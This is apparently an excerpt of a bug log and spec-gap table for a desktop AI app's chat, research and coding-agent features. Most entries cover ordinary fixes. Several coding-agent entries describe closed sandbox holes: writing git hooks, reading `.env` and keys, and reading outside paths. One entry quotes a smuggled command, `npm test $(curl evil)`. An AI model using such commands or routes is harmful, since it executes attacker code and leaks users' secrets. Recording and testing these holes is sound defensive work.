| B-136 | P3 | Chat | Skipping video and social hosts ran before the site rules, so an excluded x.com was reported as "skipped" instead of refused by the rule. | `test_research_source_rules` | code | Fixed (2026-10-30): the rules run first, and links the user chose are never skipped | owner review |
| B-137 | P2 | Research | When the writer returned nothing (a free OpenRouter model answering HTTP 429) though evidence was in, a Standard answer said "No source could be read", which was false. | Live run on OpenRouter with Tavily, 2026-10-31 | live | Fixed (2026-10-31, `b8e65e1`): the answer is the sources' own sentences, tagged and cited, with the usual check note and sources | owner review |
| B-138 | P3 | Research | A Deep report with no written section showed "## Summary" twice, then the interim brief. | Same live run | live | Fixed (2026-10-31, `b8e65e1`): the report is the cited evidence, and a missing summary is filled from it under the one heading | owner review |
| B-139 | P3 | Research | Quotes read from full pages carried the page's Markdown ("# LiFePO4 …", table bars, link brackets), and a page's menu, title and heading joined on one line was quoted as its best sentence. | Live runs, OpenRouter and local | live | Fixed (2026-10-31, `b8e65e1`, `58f8cce`): sentences are plain text, a heading mark inside a line ends a sentence, and a title or menu counts half in the floor's ranking | owner review |
| B-140 | P1 | Research | On a local model the heuristic route read "latest" and "recent" as "this week", and the gate then dropped every result as too old, so the answer had no source. | Live local run, 2026-10-31 | live | Fixed (2026-10-31, `15b3f78`): "latest" and "recent" mean a year, "news" and "this month" a month, "today" and "this week" a week; with fewer than three sources in the window, the newest older ones are kept | owner review |
| B-141 | P2 | Research | Deep on a local model gave its first token at 130–140 s: the plan, triage and evidence calls each ran to their deadlines, and the summary came after the whole report. | Live local run, 4 Deep questions | live | Fixed (2026-10-31, `58f8cce`): those steps come from code on a local model and the summary streams first; first token 6–26 s | owner review |
| B-142 | P2 | Research | A local Deep report written from the whole ledger tagged none of its sentences, so the run was labelled model knowledge though its summary was cited from the web. | Live local run; the harness now records the report's check | live | Fixed (2026-10-31, `320f433`): a shorter ledger and the tagging rule repeated after it; a report that still tags nothing keeps its sentences as unverified ("mixed"), followed by the sources' own words, cited | owner review |
| B-143 | P3 | Research | Two tags of one source streamed in different chunks showed as "[4][4]". | Live local run | live | Fixed (2026-10-31, `320f433`): the citation stream drops a citation that repeats the one just shown | owner review |
| B-144 | P3 | Research | A pasted link was read with a fixed 12 s window, past Standard's search deadline. | Reading the pipeline for the live runs; `test_a_link_is_read_within_the_modes_search_time` | code | Fixed (2026-10-31, `d05a02b`): the read keeps to the mode's search deadline | owner review |
| B-145 | P1 | Security | Advisories published since the 2026-10-25 audit: <br>• `pypdf` 6.21.2: CVE-2026-119203 – 119209, crafted PDFs that loop forever or use large memory; fixed in 6.21.3 and 6.21.4. Flow parses untrusted PDFs, though in a bounded, killable subprocess. <br>• Pillow 12.3.0: PYSEC-2026-4327 (raw P;2L/P;4L decoding) and PYSEC-2026-4332 (JPEG draft scaling); fixed only in 13.0. <br>• `minimatch` below 11.0.1 (GHSA-g3hv-75wg-m249), in the lint and build tooling; fixed only in 11.0.1. | `scripts/audit-python.py`; `npm audit` in frontend and desktop | tool | Fixed (2026-10-31): <br>• `pypdf` 6.21.4, in the lock and as the security floor. <br>• The two Pillow advisories are reviewed like B-114: no Flow module decodes an image. <br>• `minimatch` is reviewed by ID in the new `scripts/audit-node.mjs`, which CI now runs. It is dev-only, and no tool raises `optimizationLevel` from its default of 1, below the advisory's 2. The script fails on any other advisory, and on this one too if it ever reaches a production dependency. | owner review |
| B-146 | P1 | Code map | Selecting a file or a search result blanked the map until "Fit". Sigma re-indexes at once and rescales on the next frame, and any highlight schedules that, so `getNodeDisplayData` read in the gap returned raw layout coordinates and the camera flew to (-42, -614). On the 3-file fixture frames are too quick for it to show. | Reviewing the map on this repository, then reading the camera in a debug build | `codeGraph.test.ts` pins the position to Sigma's own normalization; a labels-layer check on the 3,000-file map in `performance.spec.ts` | Fixed (2026-11-01): the target is computed from the graph, with no gap to fall into. |
| B-147 | P2 | Code map | The Tests filter did nothing at the Areas level, and tests took part in clustering and naming: this repository had 103 areas, 96 sharing a colour, application code under "backend/tests (ws)", and two areas both called "backend/tests (base)". | Reviewing the map on this repository | `test_codegraph_areas.py` | Fixed (2026-11-01, ADR-044): 13 areas here. |
| B-148 | P2 | Code map | The Folders level sized folders by links, so `frontend` (221 files) was an unlabelled speck, and stacked everything unlinked in one column. | Reviewing the map on this repository | `codeGraph.test.ts` | Fixed (2026-11-01): sized by files, always labelled, a grid for what has no links. |
| B-149 | P3 | Code map | Jumping to a symbol zoomed in so far that the neighbours it opened to show were off screen, and a list row removed while focused left its highlight behind. | Reviewing the map on this repository | `CodeMap.test.tsx` | Fixed (2026-11-01): a map small enough to see whole stays whole. |
| B-150 | P3 | Evaluation | The code map's frame-rate check measured about 25 dots, not the 1,500-node cap it is named for: once large repositories began opening on Areas, it stayed on that level and kept reporting a healthy figure. | Reading a failed check's page snapshot | `performance.spec.ts` now selects the Files level and waits for its list | Fixed (2026-11-01): 1,500 nodes at a median 16.7 ms a frame, p95 116.5 ms, in headless software WebGL with an evaluation running on the same machine. |
| B-151 | P1 | Coding agent | The agent was never told its operating system or shell, and commands ran in Windows PowerShell 5.1, where `&&` is a syntax error and `head` and `mkdir -p` do not exist. Failed shell commands were most of the wasted steps in the first evaluation. | First evaluation on `qwen3.5:2b` | `test_command_environment.py` | Fixed (2026-11-01, ADR-045): Git Bash where it is installed, and the prompt says which. |
| B-152 | P2 | Coding agent | A command waiting for input hung until its timeout, on a terminal Vitest sat in watch mode the same way, and output kept only its start, so an error at the end of a long test run was lost. A test printing a check mark raised under Python's cp1252 pipe on Windows. | Reading `sandbox/local_sandbox.py` against the design document | `test_command_environment.py` | Fixed (2026-11-01, ADR-045). |
| B-153 | P2 | Coding agent | `run_tests` required a command, and a small model called it with none or an empty one, which was refused and cost a step. | First evaluation on `qwen3.5:2b` | `test_command_environment.py` | Fixed (2026-11-01): it runs what the project declares. |
| B-154 | P1 | Coding agent | Every tool stopped at the 60-second setting whatever it asked for, so a test suite over a minute was killed although `run_tests` offers 300 s. | Reading `tools/registry.py` against the design document | `test_tool_time_limits.py` | Fixed (2026-11-01, ADR-046). |
| B-155 | P1 | Coding agent | Stop did not reach the project's checks: up to 300 s each, up to six of them. | Reading `agent/verify.py` against the design document | `test_tool_time_limits.py` | Fixed (2026-11-01, ADR-046): about half a second. |
| B-156 | P2 | Coding agent | A process whose parent had gone survived the kill, and nothing ended a command's processes if Flow crashed. A server a command left running held the output pipe, so the tool waited out its whole timeout: `sleep 60 & echo started` took 45 s to return. | Writing real process-tree tests | `test_command_job.py` | Fixed (2026-11-01, ADR-046): Job Objects on Windows, and the same tool call returns in about a second. |
| B-157 | P1 | Coding agent | Nothing protected `.git`: the agent could write `.git/hooks/pre-commit`, which runs at the next commit even in a workspace where commands are off. | Reading `sandbox/jail.py` against the design document | `test_protected_paths.py` | Fixed (2026-11-01, ADR-047): refused in every mode. |
| B-158 | P1 | Coding agent | `.env` and private keys could be read or searched into the prompt, the stored history and, on a cloud model, off this machine, with no question asked. | Reading `tools/code/read_file.py` against the design document | `test_protected_paths.py` | Fixed (2026-11-01, ADR-047): reading asks, in every mode, and search leaves them out. |
| B-159 | P1 | Coding agent | The allowlist split only on chain operators, so `npm test $(curl evil)` and `pytest > ../../x` passed as `npm test` and `pytest`, and a redirect could write `.git/hooks/pre-commit`. | Reading `tools/code/policy.py` against the design document | `test_command_policy.py` | Fixed (2026-11-01, ADR-048). |
| B-160 | P2 | Coding agent | Every command on the local sandbox asked a network question: two prompts per command, even in Full auto. | Reading `tools/code/run_command.py` against the design document | `test_command_policy.py` | Fixed (2026-11-01, ADR-048): only a command that may need the network asks. |
| B-161 | P2 | Coding agent | Two conversations could run in one folder at once, and overwrite each other's edits. | Reading `run_registry.py` against the design document | `test_turn_snapshots.py` | Fixed (2026-11-01, ADR-049). |
| B-162 | P2 | Coding agent | The whole workspace was snapshotted before every turn, even a plain question, for up to two minutes before the first token, with no file size limit and no pruning. | Reading `ws.py` and `checkpoints.py` against the design document | `test_turn_snapshots.py` | Fixed (2026-11-01, ADR-049): taken before the first change, 50 MB per file, newest 100 kept. |
| B-163 | P1 | Coding agent | Rolling back failed for any file with a non-ASCII name: git quoted the name in its output, and the quoted form named no file. | Randomized rollback test | `test_turn_snapshots.py` | Fixed (2026-11-01, ADR-049): names are read NUL-separated. |
| B-164 | P1 | Coding agent | A test run reporting failures counted as a failed tool call, so 10 of 60 runs in the first evaluation ended on "every tool call failed", on the very output they needed. The model was also told to "correct the call and try again", which encouraged rerunning it unchanged. | First evaluation on `qwen3.5:2b` | `test_agent_loop_calls.py` | Fixed (2026-11-01, ADR-050). |
| B-165 | P1 | Coding agent | A destructive command that matched a listed prefix ran without asking, so listing `git` in Auto would have let `git push` through. | Designing Always allow | `test_always_allow.py` | Fixed: only a command the policy finds ordinary can be listed. |
| B-166 | P2 | Coding agent | A connection with no stored conversation could reach the permission mode before it was set, and fail on a missing name. | Reading `ws.py` while adding modes | `test_permission_modes.py` | Fixed: set before anything can read it. |
| B-167 | P1 | Coding agent | The newest tool output was never shortened and one read could return 2,000 lines, so a single large read could end a run on a small model's window. | Reading `agent/context.py` against the design document | `test_stuck_detection.py` | Fixed: reads default to 400 lines, and one output takes at most a quarter of the window, cut from the middle. |
| B-168 | P1 | Coding agent | Checks were detected only at the workspace root, so a repository with `backend/` and `frontend/` got no verification at all. | Reading `agent/verify.py` against the design document | `test_verification_scope.py` | Fixed: each changed file counts for the nearest project above it. |
| B-169 | P2 | Coding agent | Failures that were already there were reported as the agent's to fix, and it spent its rounds on them. | Reading `agent/verify.py` against the design document | `test_verification_scope.py` | Fixed: checks run once before the first change where they may run unasked, and failures are compared by name. |
| B-170 | P1 | Coding agent | Each plan update rewrote the turn's user message, so the model re-read every tool output of that turn after it: the longest wait there is on a CPU. | Reading `agent/loop.py` against the design document | `test_prompt_cache.py` | Fixed: once sent, a message's context never changes, and the plan tool's reply carries the new plan. |
| B-171 | P2 | Coding agent | Compaction used the same local model by default, and its summary replaced the conversation in Ollama's one prompt cache, up to three times a turn. | Reading `ws.py` against the design document | `test_prompt_cache.py` | Fixed: on a local model, older context is cut down by rule unless a summary model is chosen. |
| B-172 | P2 | Coding agent | A guessed path such as `/workspace/util.py` or `src/stats.py` failed every call, and small models kept guessing it after being told otherwise. | First evaluation runs after shortening the prompt | `test_imagined_paths.py` | Fixed: an imagined root is dropped, and a file that exists exactly once is found, saying which it used. |
| B-173 | P2 | Coding agent | Two previews of a rewind or rollback at the same moment, or a rewind arriving during one, said "Another run is changing this workspace" with no other run there. React opens the dialog twice in a development build, which is how it showed. | `test:dev` | `test_rewind.py` | Fixed: a preview and a rewind outlast a short reservation (`reserve_workspace`). A run owning the workspace still refuses at once, and the Undo rollback never waits. |
| B-174 | P2 | Evaluation | A run the computer slept through was recorded as a result: 9.5 hours asleep read as a task timing out, because the clock keeps counting through sleep on Windows. | First full evaluation, on battery | `test_coding_evals.py` | Fixed: such a run is not recorded and the same command does it again, and the runner asks Windows not to sleep on idle. |
| B-175 | P1 | Coding agent | The repository map, on by default, lists about 38 of 220 files and no tests, and it lost more tasks than it won. On a failing test, all three runs with the map made no edit in 14-20 steps, two of them trying a `shop/tests` folder that does not exist, while all three without it fixed the bug. | The evaluation's large repositories | `test_repo_map.py`, `acceptance.spec.ts` | Fixed: off by default, with existing installs moved once (ADR-054). The switch stays, and a map that says what it leaves out is a lead for later. |
| B-176 | P3 | Runtime | The stall watchdog reported every closed lid as "The event loop was blocked for N s, freezing every session", with a stack dump, because on Windows the clock keeps counting through sleep. It also sent B-059 looking for a freeze that never happened. | The two stall logs, read against the Windows power log | `test_stall_watchdog.py` | Fixed: a pause the watchdog's own thread shared is logged as such, with no dump and no warning. |
| B-177 | P3 | Sandbox | A command that left a child running kept its output pipes open past its end, because `end_command` waited on `proc.wait()`, which returns at once for a process that has already exited. In the app they closed moments later, but in a test they outlived the event loop and failed the strict gate, on whichever test ran next. | The final `-W error` run | `test_command_job.py` | Fixed: the pipes are read to their end, within 2 s, and the reader of the output is closed first. The earlier test asserted the same wrong assumption about `wait()`. |
| B-178 | P2 | Runtime | A plain chat or research run counted as working in the selected folder, so it was refused with "Another conversation is working in this folder" while a coding run was active there, although neither touches files. | The final browser run | `test_turn_snapshots.py`, `acceptance.spec.ts` | Fixed: only a coding run keeps its folder. |
| B-179 | P2 | Coding agent | After that refusal the composer stayed on Stop and "Thinking…" for good: the server marks the error retryable, the client took that to mean the turn was still going, and with no run started nothing would ever end it. | The final browser run | `session.test.ts`, `acceptance.spec.ts` | Fixed: the refusal ends the turn and gives the composer back. |
| B-180 | P2 | Tests | The screen audit hid what it could not reach. Its click on Reject matched two buttons once diff sections gained their own, a `.catch` swallowed the error, and the unanswered approval held the folder for ten minutes, so later screens, and then `console-clean` and `local-model`, failed behind it. The recorder kept each screen's error without failing, so the "35 screens clean" of the runs since one-run-per-folder (2026-11-01) overstated it: in the last run the approval and error screens were missed at most sizes. These three tests also failed in the run before. I put that down to the laptop sleeping and to knock-ons, and passing alone seemed to confirm it, which was wrong. | The final browser run | `audit-screens.spec.ts` | Fixed: the click names the dialog's button and may not fail, and a screen that was never reached now fails the test. |
| B-181 | P3 | Tests | The screen audit's onboarding picture was the home page in every full run: earlier specs finish setup on the shared server first, the wait for the onboarding text timed out, and that was recorded without failing. So the onboarding screen was not audited at any size. | The stricter audit (B-180) | `audit-screens.spec.ts` | Fixed: the test asks for onboarding and restores the setting after, and the card has no overflow at any of the 8 sizes. |
| B-182 | P3 | Runtime | A failed send marks the socket closed and is forgiven, because the run carries on without its client. The socket's loop then read from it, which raises a bare RuntimeError, logged as "Exception in ASGI application". Cleanup still ran, so nothing was lost, but each full browser run logged 2 to 4 of these while every test passed, and "no backend errors in its log" was only ever checked by hand. | Reading the backend log after a green run | `test_ws_client_gone.py`, `check-backend-log.ts` | Fixed: it is an ordinary disconnect, and a browser run now fails if the backend logs an error. |
| B-183 | P2 | Research | A finished research run could say "Web-verified" with no web search set up. The chip read only the run's basis, which says its citations matched, and nothing on screen read the limited-sources flag, so the "Limited sources" label ADR-030 promises in the run was missing, and a chat-format answer has no report to carry it. The real-model run cited wrong papers under that chip: the check compares a sentence with the source it cites, not whether the source is the right one. | Stored events of the real-model run (`web_search_available: false`, `limited_sources: true`, `externally_verified`) | `ResearchActivity.test.tsx`, `acceptance.spec.ts` | Fixed: such a run says "Limited sources" and explains why. Model knowledge keeps its own, stronger label. |
| B-184 | P3 | Research | When the model wrote no answer, the sources' own sentences stood in for it, and the same sentence could be listed twice, once from each source or page that carried it (the owner's screenshot, 2026-11-08). | `research/engine.py` `_quotes` | `test_research_depth.py` | Fixed: a sentence is listed once, compared case- and punctuation-blind. The note no longer says "in time". |
| B-185 | P3 | Desktop | The startup screen drew light text on whatever ground the last theme left, so with a light theme its message and logo strokes were near-white on near-white. | `desktop/electron/main.cjs` `loadingPage` | `title-bar.test.mjs` | Fixed: the text and the progress track take a colour readable on the remembered ground. |
| B-186 | P3 | UI | The sidebar's rows started at four different insets (New conversation's icon at 21px, PROJECTS at 29px, RECENTS at 12px, dates and conversation titles at 16px), and the mode switcher was narrower than the controls under it, which the owner saw as rows out of line (2026-11-08). | `styles/shell.css` | `e2e/specs/layout.spec.ts` | Fixed: one column, `--sidebar-pad`, with every row's icon or first letter on New conversation's icon and every count, badge and shortcut ending on the same right edge. Date groups read as a quieter level under RECENTS. |
| B-187 | P3 | UI | With a scrollbar, the answer column sat half a scrollbar (5px at 900px) left of the chat box, because only the transcript scrolls. | `styles/chat.css`, `Conversation.tsx` | `layout.spec.ts`, `useScrollGutter.test.tsx` | Fixed: the transcript reserves both gutters and the chat box adds the same width, so both edges match at every width. |
| B-188 | P2 | Coding agent | A command naming a path outside the workspace was not asked about in Full auto, and an always-allowed prefix covered it: `type ..\secret.txt` or `cat ~/notes.txt` ran unattended. File tools were jailed; commands only refused writes out. | `tools/code/policy.py` `evaluate_command` | `test_command_outside_paths.py` | Fixed: arguments, `--flag=value` values and redirects naming an outside path, with `cd` followed and home variables counted, ask in every mode. Programs still run with the user's rights; Docker isolates them. |
| B-189 | P3 | UI | Ctrl+Shift+E seemed to do nothing after a reply. It alternated from "open", so its first press collapsed every activity block, and once a reply is written they are all collapsed already. | `store/activity.ts` | `activity.test.ts`, `e2e/specs/shortcuts.spec.ts` | Fixed: it opens them all when none is open, and collapses them all when any is. |
| B-190 | P3 | UI | Ctrl+J ("Show tool output") did nothing in Chat, which has no runtime panel. | `components/Workbench.tsx` | `e2e/specs/shortcuts.spec.ts` | Fixed: in Chat it opens the artifact panel on its Output tab, or closes it. |
| B-191 | P2 | Research | On a local model Deep always fell back to the built-in plan. ADR-058 has the model write the plan there too, but the call allowed 380 output tokens, a 4–6 sub-question plan from qwen3.5:2b ran past them, and after one continuation the call gave up ("max turns = 2"). The gap review's 200 tokens risked the same, which would silently skip the gap rounds. | `research/engine.py` `_plan`, `_reflect` | live run, 2026-11-09 (`live_tests/research_timeline.py`) | Fixed: the plan may use 900 tokens and the gap review 500; both still stop as soon as the model is done. |
| B-192 | P3 | Tests | `test_web_search_filters_what_the_engine_ignored_and_says_so` failed from 2026-11-10: its "recent" result was dated 2026-10-10 under a "month" filter, so the result aged out of the window and the app rightly left it out. `test_search_papers_passes_the_window_and_holds_papers_to_the_rules` held the same fault under "year" and would have failed in September 2027. No application defect. | `backend/tests/test_research_source_rules.py` | Last verification, 2026-11-11: release gate 2187 passed | Fixed: both tests date their results relative to today. No other test depends on a fixed date inside a recency window. |
| B-193 | P2 | Legal | `THIRD_PARTY_NOTICES.txt` did not match what ships. `uvicorn` was missing (the lock writes `uvicorn[standard]`, and the generator kept the extras). `d3-array`, `d3-path` and `d3-shape` at their nested versions showed the hoisted copy's ISC instead of their own BSD-3-Clause. Nine entries had no licence text, because the published packages leave it out. CPython, OpenSSL, zlib-ng, SQLite, the PyInstaller bootloader, Microsoft's C runtime and `elevate.exe` were not mentioned, and MPL-2.0 packages did not say where their source is (section 3.2). `fastembed` read "Other/Proprietary" from a wrong classifier beside its Apache-2.0 licence. Separately, Pydantic's mypy plugin froze the type checker into the backend. | `scripts/generate-notices.py`, `backend/flow-server.spec` | `test_third_party_notices.py`, `legal.test.mjs`; `flow-server.exe` read back: only Flow's own code is unlisted | Fixed: the generator reads each nested copy's folder and what the built backend really contains, adds a runtime section, and takes missing texts from `scripts/notices/` (copied from each project's repository). mypy is excluded from the freeze. `generate-notices.py --check` now fails a Windows release whose notices are out of date. |
| B-194 | P3 | UI | The report card's MD, DOCX and PDF links sat 2 px apart and read as one run of text. | `styles/chat.css`; screen pictures `13-research-conversation` | `e2e/specs/responsive.spec.ts` | Fixed: they use the spacing token. |
| B-195 | P3 | UI | Changing the accent colour recoloured Think and web search but left the model's ready dot beside Send, the web search chip under the top bar, the provider and search "healthy" labels, the mode pages' connected dot and Research's "Web verification available" card in the fixed success green. | `styles/shell.css`, `hub.css`, `settings.css` | `styles/ready-accent.test.ts`; screen pictures in four accents, both themes; `e2e/specs/accessibility.spec.ts` | Fixed: what says a model or service is connected or ready takes the accent; its text mixes in the text colour, as the Think pill does, so every accent clears 4.5:1. Outcomes (tests passed, lines added, approve) stay green, so success and failure never share a colour. |
| B-196 | P3 | UI | A code block's bar spread Wrap and Canvas across its width (`justify-content: space-between` with four items), so the buttons sat in the middle of the bar instead of beside Copy. | `styles/chat.css` | `styles/ready-accent.test.ts` | Fixed: the language label keeps the left and the buttons sit together on the right. |
| B-197 | P2 | Projects | A conversation started with a project's "New … conversation in this project" was saved outside the project, in the sidebar's Recents, whenever another conversation had been open when the project was opened (the owner's "kaggle" project: two of three new conversations, one of them in Code mode). The button changed the route to `/mode/new?in=<project>` without leaving the open conversation. In that render the workbench still saw the old conversation's id, read it as the one the new draft had just created, and sent the route back to it, dropping `?in`, so the first message created a conversation with no project. Starting from an empty new conversation worked, which is why some did land in the project. | `components/Workbench.tsx` (draft adoption), `components/ProjectView.tsx` | `e2e/specs/projects.spec.ts` (Chat and Code, with and without a conversation open: failed 2 of 4 before the fix), `ProjectView.test.tsx` | Fixed: the workbench adopts only a conversation the store still holds, so no new-conversation route can fall back to an old one; on its own this passes all four cases. The project's button also leaves the open conversation first, as every other new-conversation control does. |
| B-198 | P2 | Projects | Inside a project's conversation, New conversation (the sidebar, Ctrl+N, `/clear`, the palette) started the next conversation outside the project, in Recents, and nothing on screen said which project a conversation belonged to. | `components/Workbench.tsx`, `TopBar.tsx`, `TitleBar.tsx`, `Conversation.tsx`, `store/session.ts` | `e2e/specs/projects.spec.ts` ("inside a project, New conversation stays in it…"), `TopBar.test.tsx`, `TitleBar.test.tsx`, `session.test.ts` | Fixed (ADR-059): new conversations start in the screen's project; the top bar reads "project / conversation" and opens the project; the title strip reads the same; "Start outside the project" leaves it. |
| B-199 | P3 | UI | One long project name widened every row of the sidebar's project list past its column, pushing each row's mode badge 5 px into the scroll gutter (and further for longer names). The list's grid had an implicit `auto` column, which grows to the longest unwrapped name; the conversation list was fixed for the same fault earlier. Found when the new project tests' names ran before the layout check. | `styles/shell.css` `.project-rows` | `e2e/specs/layout.spec.ts` after `projects.spec.ts` on the same data (failed, then passed) | Fixed: `grid-template-columns: minmax(0, 1fr)`, so names shorten with an ellipsis instead. |
| B-200 | P3 | UI | The modes had no colours of their own. Code's badge got no colour class in the sidebar, project rows or the project page, so it was plain grey there while the top bar's was the accent; Chat took the accent too, so Chat and Code looked alike and both changed with the Appearance colour; Research borrowed the warning amber. | `styles.css` tokens, `shell.css` `.mode-badge`, `hub.css` icons, `ProjectList.tsx` `modeBadgeClass`, `SessionList.tsx`, `ModeHome.tsx`, `WorkflowLanding.tsx` | `styles/mode-colours.test.ts` (tokens in both themes, contrast on every family, nothing reads the accent) | Fixed (ADR-060): `--mode-chat` coral, `--mode-research` honey, `--mode-code` plum, fixed in every theme and family, on every badge and mode icon. |
| B-201 | P3 | Tests | The accessibility scan could measure a screen mid-animation: it waited a fixed 400 ms, and the research report card fades in once the run has ended, so one run read its meta line at 65% opacity (2.83:1) though the colour clears 4.5:1. No application defect. | `e2e/specs/accessibility.spec.ts` `scan` | the scan, twice in a row | Fixed: the scan waits until no finite animation is still running. |

## 6. Spec gaps

Status against each spec requirement: **Present** (meets it), **Partial** (exists but falls short), **Missing**.
Statuses were brought up to date at the end of Phase 9. The evidence column keeps the Phase 0 finding
for history; what was built for each task, and how it was verified, is in PROGRESS.md.
`Task` is the PLAN.md task that closes the gap. Evidence paths are relative to the repo root.

### 6.0 Requirements carried over from earlier work

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | ----------------------------------------------------------------------- | ------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| G-0.1 | Code mode needs a workspace folder; always visible; file tools confined | Implemented (task 5.1, 5.2; see PROGRESS) | Native picker (`desktop/electron/preload.cjs` `selectWorkspace`), name and branch in `TopBar.tsx`, jail in `backend/app/sandbox/jail.py`. No recent-workspaces list; junction, case-folding and long-path cases untested. | 5.1, 5.2 |
| G-0.2 | Every agent tool individually allow / ask / deny | Implemented and verified (2026-10-13 review) | Bounded global/workspace/session tool maps and Permissions tables; capability denials still win. Decision-path and nonexecution tests remain in the final test phase. **Verified:** `test_tool_permissions.py` covers every decision path (deny never runs, ask → approve / reject / timeout, allow over a capability's ask, a denied capability never revived, saved former names, allow-for-session); e2e "a tool set to Deny is never run" and "allowing for the session stops the same question". | 2.7 |
| G-0.3 | Research works with no search key, labelled limited | Implemented (Phase 7); live eval: owner | DuckDuckGo HTML fallback plus a "research basis" banner (`ws.py` `_optional_search_runtime`, `frontend/src/lib/researchCapability.ts`). No key-free scholarly sources; label is not "Limited sources"; uncited model-knowledge claims not marked. | 7.4, 7.7 |
| G-0.4 | Research is a real tool-calling loop | Present | `agent/factory.py` `build_research_loop`. Becomes an orchestrated pipeline in 7.2. | 7.2 |
| G-0.5 | Back to home / mode selector from any mode | Implemented (task 3.1; see PROGRESS) | Back goes to the mode home; the Chat/Code/Research switcher lives only in the workbench sidebar and disappears when it is collapsed. | 3.1 |
| G-0.6 | Settings close with X and Esc, back to where you were | Implemented (task 3.2; see PROGRESS) | `SettingsDrawer.tsx` closes correctly, but unsaved edits are discarded silently (B-016). | 3.2 |

### 6.1 Foundations (spec Phase 1)

| ID | Requirement | Status | Evidence and gap | Task |
| ------ | ------------------------------------------------------------------------- | --------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-1.1 | Clean install with documented Windows commands | Fixed 2e95958 | Fresh setup in a path with spaces, missing-renderer boot check and real Electron onboarding/chat/diagnostics/shutdown pass. | 1.1 |
| G-1.2 | Strict typing (TS strict; mypy or pyright) | Fixed e0d90a7 | Strict TS app/config checks and mypy on 121 app modules for Windows/Linux paths; four ignores removed; 807 backend tests pass. | 1.2 |
| G-1.3 | Linter + formatter + pre-commit hook | Fixed (1.3) | Full requested Ruff rules/format, shared ESLint 10/Prettier, strict typing, seven installed local hooks and CONTRIBUTING instructions pass. Mechanical formatting is separate (8ad9aaf); backend 809/4 existing privilege skips, frontend 463 and real Electron flow pass. | 1.3 |
| G-1.4 | Unit/integration/e2e harness; mock LLM with recorded fixtures | Implemented; live OpenRouter recordings deferred (the account has no credit; Ollama recordings are live) | Versioned redacted record/replay, five live Ollama and five explicitly synthetic OpenRouter adapter fixtures pass network-denied loop tests. Full backend 819/4 existing privilege skips, frontend 463; branch/line coverage reports generated. Live OpenRouter capture remains unavailable without a configured credential-store profile and is not marked passed. | 1.4 |
| G-1.5 | CI on Windows and Linux: install, lint, typecheck, test, build | Implemented and verified locally; hosted runs need a push, which is not authorised (D2) | New Windows/Linux source matrix and shared sequential source/release gates include full lint/format/mypy/tsc, coverage, tests, contracts, build, browser acceptance and audits. Separate Windows Electron project, actionlint 1.7.12 and Bash/PowerShell syntax pass. Source/release gates pass (819 backend/4 existing skips, 463 frontend, two browser scenarios and one Electron scenario); Windows rebuild/metadata/checksums/seven fuses and packaged/portable boot smokes pass. PowerShell failure probe rejects masking a native failure. Hosted action execution/uploads/attestations and native Linux remain unverified prerequisites. No push, tag or signing was performed. | 1.5 |
| G-1.6 | One typed config, `.env.example`, startup validation | Implemented (task 1.6; see PROGRESS) | Frozen Pydantic configuration integrates all runtime/live environment consumers, validates inputs before READY and preserves storage/execution defaults. Environment-template completeness and 42 Python/three native regressions pass. Implicit mock removed; unconfigured sockets give actionable errors and native auth probes allow onboarding. Full gate 861 backend/4 existing skips, 463 frontend, browser and real Electron acceptance pass. | 1.6 |
| G-1.7 | Secrets in the OS store, never in logs; redaction everywhere | Implemented (task 1.7; see PROGRESS) | Record-creation filter protects backend arguments/tracebacks; configured/resolved opaque credentials are registered only in memory. Native/vLLM log buffering prevents split-token leaks. REST/WS errors, provider/vector/operation health and legacy audit exports pass planted-key tests. Final backend 876/4 existing skips, frontend 463 and Electron pass. New diagnostics ZIP/save-action redaction is additionally verified under 1.9. | 1.7 |
| G-1.8 | Global error boundary, global handlers, typed errors, actionable messages | Implemented (task 1.8; see PROGRESS) | Canonical REST JSON, server request IDs, CSP/security headers on every response and generated error-code registry. Provider completion/agent/wire codes retain hints. Independent panel Retry, one lazy-import retry plus reload, bounded metadata-only global error/rejection reports and observed cleanup failures. Backend 886/4 existing skips, frontend 470, types/build/contracts/browser/Electron pass. Draft-to-session remount caught and fixed with a lifecycle regression. Failed/cancelled run outcomes remain 2.6. | 1.8 |
| G-1.9 | Structured rotating log in app data + Export diagnostics | Implemented (task 1.9; see PROGRESS) | JSON formatter, 10 MiB/five-backup rotation, configured level and request/run/session contexts route backend/Uvicorn logs. Exact Proactor reset filter forwards unrelated failures. Fixed authenticated ZIP route exports redacted bounded logs, versions, public settings, stored health and run metadata. Native save dialog accepts no renderer URL/path/bytes and rejects redirects/oversized responses. Eight Python, five native and two frontend regressions; 894 backend/4 existing skips, 472 frontend and browser pass. Real Electron export saves a readable ZIP with valid JSON logs, excludes a planted credential and reports zero application console problems. Final frozen packages remain 8.4. | 1.9 |
| G-1.10 | Versioned SQLite migrations in app data, backup before each | Fixed 65fc73c | Ordered transcript ledger, SQLite backup API for both stores, WAL-safe copies, retention and transactional failure recovery; nine regressions. | 1.10 |

### 6.2 Shared core (spec Phase 2)

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | ------------------------------------------------------------------------------------------------------------------ | ---------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-2.1 | One provider interface: streaming, tools, vision, thinking, cancellation, usage | Implemented (task 2.1; see PROGRESS) | Typed text/image/PDF parts, reasoning effort/budget, tool choice, stop/cache hints and typed redacted ProviderError metadata extend the existing seam. Schema v9 preserves IDs/text/parts through backed-up upgrades and stamp repair; adapters never open unresolved paths. Missing/malformed primary usage is unknown, optional cache counts preserve reported zero, replay retains typed errors. 42 new backend cases and one frontend case; 936 backend/4 existing skips, 473 frontend, source gate and browser persistence pass. Public attachments/model gating/ledger UI remain 4.4/2.4/2.9. | 2.1 |
